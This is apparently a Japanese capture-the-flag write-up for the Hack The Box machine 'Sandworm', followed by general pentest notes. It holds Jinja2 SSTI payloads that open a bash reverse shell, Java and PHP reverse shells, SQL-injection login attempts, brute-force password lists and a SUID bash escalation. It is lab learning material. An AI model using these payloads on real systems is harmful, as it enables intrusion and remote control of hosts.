# Machine - sandworm
## port scan

SSHとHTTPだけでなく、HTTPSもある。

```text
#script無し、全探索
nmap  -Pn -p- --min-rate 5000 -oN nmapAll.txt sandworm.htb  
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https


# その後、ポート指定して、スクリプト検索
nmap -sV -sC -Pn -p 22,80,443 --min-rate 5000 -oN nmapSelected.txt sandworm.htb 

PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 b7:89:6c:0b:20:ed:49:b2:c1:86:7c:29:92:74:1c:1f (ECDSA)
|_  256 18:cd:9d:08:a6:21:a8:b8:b6:f7:9f:8d:40:51:54:fb (ED25519)
80/tcp  open  http     nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to https://ssa.htb/
443/tcp open  ssl/http nginx 1.18.0 (Ubuntu)
| ssl-cert: Subject: commonName=SSA/organizationName=Secret Spy Agency/stateOrProvinceName=Classified/countryName=SA
| Not valid before: 2023-05-04T18:03:25
|_Not valid after:  2050-09-19T18:03:25
|_http-title: Secret Spy Agency | Secret Security Service
|_http-server-header: nginx/1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

UDP
$ sudo nmap -sU -top-ports 20 -oN nmapUDP.txt sandworm.htb
```

## ACCSS

ssa.htbにリダイレクトされるため、/etc/hostsに追加。

httpsを強制されるようだ。

PGPで暗号化して、メッセージを送る必要があるようだ。
ガイドページに暗号の方法が説明してある

https://ssa.htb/guide


### PGPの使い方

https://okumuralab.org/~okumura/misc/220628.html

#### 公開鍵、秘密鍵を作成

```
$ gpg --gen-key
```

#### サーバの公開鍵をgpgのkeyringに登録する
公開鍵はここにある。 https://ssa.htb/pgp

```
┌──(kali㉿kali)-[~/htb/sandworm/pgp]
└─$ gpg --import ssa_pubkey.txt    
gpg: key C61D429110B625D4: public key "SSA (Official PGP Key of the Secret Spy Agency.) <atlas@ssa.htb>" imported
gpg: Total number processed: 1
gpg:               imported: 1
```

#### 自分の公開鍵を確認する

```
gpg -a --export
```

#### メッセージを暗号化する

相手の公開鍵を使ってメッセージを暗号化する。
```
$ gpg -ear atlas@ssa.htb myMessage.txt
```

 myMessage.txt.asc  というファイルが生成される。

#### 自分の公開鍵で暗号化されたメッセージを復号する

```
┌──(kali㉿kali)-[~/htb/sandworm/pgp]
└─$ gpg enc_by_myPublickey.txt 
gpg: WARNING: no command supplied.  Trying to guess what you mean ...
motohagpg: encrypted with 3072-bit RSA key, ID A053A4E4CC00F2C9, created 2023-08-16
      "yamada <yamada@example.com>"
gpg: enc_by_myPublickey.txt: unknown suffix
Enter new filename: tmp.txt
```

#### メッセージに署名する

```
┌──(kali㉿kali)-[~/htb/sandworm/pgp]
└─$ gpg --clear-sign myMessage.txt

┌──(kali㉿kali)-[~/htb/sandworm/pgp]
└─$ cat myMessage_signed.txt 
-----BEGIN PGP SIGNED MESSAGE-----
Hash: SHA512

helloWorld
-----BEGIN PGP SIGNATURE-----

iQGzBAEBCgAdFiEEO8VZhVzT5nbcYCw9RinOXDRYAHsFAmTcg70ACgkQRinOXDRY
AHsa0AwApBVUolB21mt7S6OZoLChSFVdySnaBhfuBvqJT+lWr6RhXvClrn5yDe44
UIgBNSNsnK5iJ4jKAUgmtrItylueWmq73H4WHiq3i3binl4HkHmgacYUuZgoa26y
OND4SsYQ3CjeAZKxljegISkhebc/szb35cYelXWqHApmNbJrC4FHSeBtsYD5xy3V
VBiWxX7YqA25+MPBhqEpVjeYh0Xxn2j1G7eOCFjt6N9yGzwMVTQfFV9QRu1I2iob
jpQ8CKY8ZXcX2o/GgIyXzxr6ggL2M8xO8+hNHP9obQxA4tQwoixZ/4jpj8wFCig6
J6e31MBkptMQwQLZ7XVjljNOCTgwz3Bx6tYajvkkfl06EFvKIvp+RlqbMbw4iAjt
iVdUWz53NVD60SG9BSINnJFXnoq12mQJJdgBMT9ZyPgMR4Gl1lBcSf6M+vASN+Hj
DaKagTwN4xcewIqDlHCyr3TnFYL4VFwh0yn3upCLSbzEtZraAjn2e/khRtANGJY6
XxKZ+xK9
=JxeZ
-----END PGP SIGNATURE-----
```
#### ベリファイする
```
┌──(kali㉿kali)-[~/htb/sandworm/pgp]
└─$ gpg -d verify-test.txt            
This message has been signed with the official SSA private key.

Import our public key linked above into your keychain and use your favorite program to verify this message. PGP signatures are the only reliable way to verify someone's identity within Cyberspace, and ensure secure and private communication between two parties.

Knowing how to Encrypt/Decrypt messages, as well as verifying them is an imperative skill if you wish to conduct yourself securely, without any prying eyes on you.

Make sure you use verified, open-source programs such as KGpg, Kleopatra, OpenPGP, etc.

And finally, rule number one in asymmetric encryption is to keep your PRIVATE key safe. It is for your eyes only.

SSA
gpg: Signature made Thu 04 May 2023 12:13:47 PM EDT
gpg:                using RSA key D6BA9423021A0839CCC6F3C8C61D429110B625D4
gpg: Good signature from "SSA (Official PGP Key of the Secret Spy Agency.) <atlas@ssa.htb>" [unknown]
gpg: WARNING: This key is not certified with a trusted signature!
gpg:          There is no indication that the signature belongs to the owner.
Primary key fingerprint: D6BA 9423 021A 0839 CCC6  F3C8 C61D 4291 10B6 25D4

```

### 秘密鍵/公開鍵を削除する

鍵一覧を表示して、鍵ID指定で削除できる。

```
┌──(kali㉿kali)-[~/htb/sandworm]                                                                                                                                                       
└─$ gpg --list-key                                                                                                                                                                     
gpg: checking the trustdb                                                                                                                                                              
gpg: marginals needed: 3  completes needed: 1  trust model: pgp                                                                                                                        
gpg: depth: 0  valid:   2  signed:   0  trust: 0-, 0q, 0n, 0m, 0f, 2u                                                                                                                  
gpg: next trustdb check due at 2025-08-26                                                                                                                                              
/home/kali/.gnupg/pubring.kbx                                                                                                                                                          
-----------------------------                                                                                                                                                          
pub   rsa4096 2023-05-04 [SC]                                                                                                                                                          
      D6BA9423021A0839CCC6F3C8C61D429110B625D4                                                                                                                                         
uid           [ unknown] SSA (Official PGP Key of the Secret Spy Agency.) <atlas@ssa.htb>                                                                                              
sub   rsa4096 2023-05-04 [E]                                                                                                                                                           
                                                                                                                                                                                       
pub   rsa3072 2023-08-27 [SC] [expires: 2025-08-26]
      36EDC9C12B3E8E2D6BFB0BCAD9A88DF609794C4E
uid           [ultimate] {{10*7*7}} <yamada2@example.com>
sub   rsa3072 2023-08-27 [E] [expires: 2025-08-26]

pub   rsa3072 2023-08-27 [SC] [expires: 2025-08-26]
      D95F8081834958089D8CECCCAC6CE84B1C5A1EA2
uid           [ultimate] {{10*7*7}} <yamada2@example.com>
sub   rsa3072 2023-08-27 [E] [expires: 2025-08-26]


┌──(kali㉿kali)-[~/htb/sandworm]
└─$ gpg --delete-secret-and-public-key 36EDC9C12B3E8E2D6BFB0BCAD9A88DF609794C4E
gpg (GnuPG) 2.2.40; Copyright (C) 2022 g10 Code GmbH
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.


sec  rsa3072/D9A88DF609794C4E 2023-08-27 {{10*7*7}} <yamada2@example.com>

Delete this key from the keyring? (y/N) y
This is a secret key! - really delete? (y/N) y

pub  rsa3072/D9A88DF609794C4E 2023-08-27 {{10*7*7}} <yamada2@example.com>

Delete this key from the keyring? (y/N) y


```

## Enumulation

ログインページがある。

```text
┌──(kali㉿kali)-[~/htb/sandworm/pgp]
└─$ gobuster dir -u https://ssa.htb -w  ~/SecLists/Discovery/Web-Content/common.txt -k -x 301

===============================================================
2023/08/16 04:30:02 Starting gobuster in directory enumeration mode
===============================================================
/about                (Status: 200) [Size: 5584]
/admin                (Status: 302) [Size: 227] [--> /login?next=%2Fadmin]
/contact              (Status: 200) [Size: 3543]
/guide                (Status: 200) [Size: 9043]
/login                (Status: 200) [Size: 4392]
/logout               (Status: 302) [Size: 229] [--> /login?next=%2Flogout]
/pgp                  (Status: 200) [Size: 3187]
/process              (Status: 405) [Size: 153]
/view                 (Status: 302) [Size: 225] [--> /login?next=%2Fview]
```

### サブドメイン探索

サブドメインが無いか探索する。特になさそう
 
```
┌──(kali㉿kali)-[~/htb/topology]
└─$ sudo wfuzz -w /home/kali/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -c -f wfuzz-output.txt -u "ssa.htb" -H "HOST:FUZZ.ssa.htb" --hc 301 --hh 6767  

```
```
┌──(kali㉿kali)-[~/htb/sandworm]
└─$ ~/go/bin/subfinder -d ssa.htb

               __    _____           __         
   _______  __/ /_  / __(_)___  ____/ /__  _____
  / ___/ / / / __ \/ /_/ / __ \/ __  / _ \/ ___/
 (__  ) /_/ / /_/ / __/ / / / / /_/ /  __/ /    
/____/\__,_/_.___/_/ /_/_/ /_/\__,_/\___/_/

                projectdiscovery.io

[INF] Current subfinder version v2.6.2 (latest)
[INF] Loading provider config from the default location: /home/kali/.config/subfinder/provider-config.yaml
[INF] Enumerating subdomains for ssa.htb
[INF] Found 0 subdomains for ssa.htb in 2 seconds 967 milliseconds
```


### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試すも、見つからず。

```
┌──(kali㉿kali)-[~/htb/sandworm]  
└─$ hydra -L ids.txt -P pass.txt  10.10.11.218 http-post-form "/login:username=^USER^&password=^PASS^&button=:Invalid credentials."                                                        
```

### GPGでテンプレートインジェクション

秘密鍵、公開鍵を作るときに、Real namenにテンプレートインジェクションを試してみる。

```
┌──(kali㉿kali)-[~/htb/sandworm]                                                           
└─$ gpg --gen-key                                                                          
gpg (GnuPG) 2.2.40; Copyright (C) 2022 g10 Code GmbH                                       
This is free software: you are free to change and redistribute it.                                                                                                                     
There is NO WARRANTY, to the extent permitted by law.                
                                                                                           
Note: Use "gpg --full-generate-key" for a full featured key generation dialog.             
                                                                                           
GnuPG needs to construct a user ID to identify your key.                                   
                                                                                           
Real name: {{10*7*7}}                        
Email address: yamada2@example.com                                                                                                                                                     
You selected this USER-ID:                                                                 
    "{{10*7*7}} <yamada2@example.com>"                                                     
                                           
```

適当なメッセージファイルに署名して、
下記で公開鍵＋署名テキスト欄に入力してVerify Signatureをすると、テンプレート内が計算できていることがわかる。
>  gpg: Good signature from "490 " [unknown] [GNUPG:] VALIDSIG 

https://ssa.htb/guide/encrypt
(一番したから２個めのテキストフォーム)


### Server-Side Template Injection (SSTI attack)
https://kleiber.me/blog/2021/10/31/python-flask-jinja2-ssti-example/
https://github.com/d4t4s3c/Offensive-Reverse-Shell-Cheat-Sheet#server-side-template-injection

```

{{self.__init__.__globals__.__builtins__.__import__(‘os’).popen(‘id’).read() }}

{{self.__init__.__globals__.__builtins__.__import__(‘os’).popen(‘bash -i >& /dev/tcp/10.10.14.15/4242 0>&1’).read() }}

{{self.__init__.__globals__.__builtins__.__import__(‘os’).popen(‘echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xNS80MjQyIDA+JjE=" | base64 -d | bash’).read() }}


```














## Access

### HTTPに繋いでみる。

### #impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
                                                       
```

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```


```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。

### bashのセットUIDビット

```
chmod u+s /usr/bin/bash
```

-pオプションをつけることで、bashの所有者rootとしてログインできる。
```victim
sau@pc:~$ bash -p
bash-5.0# 
```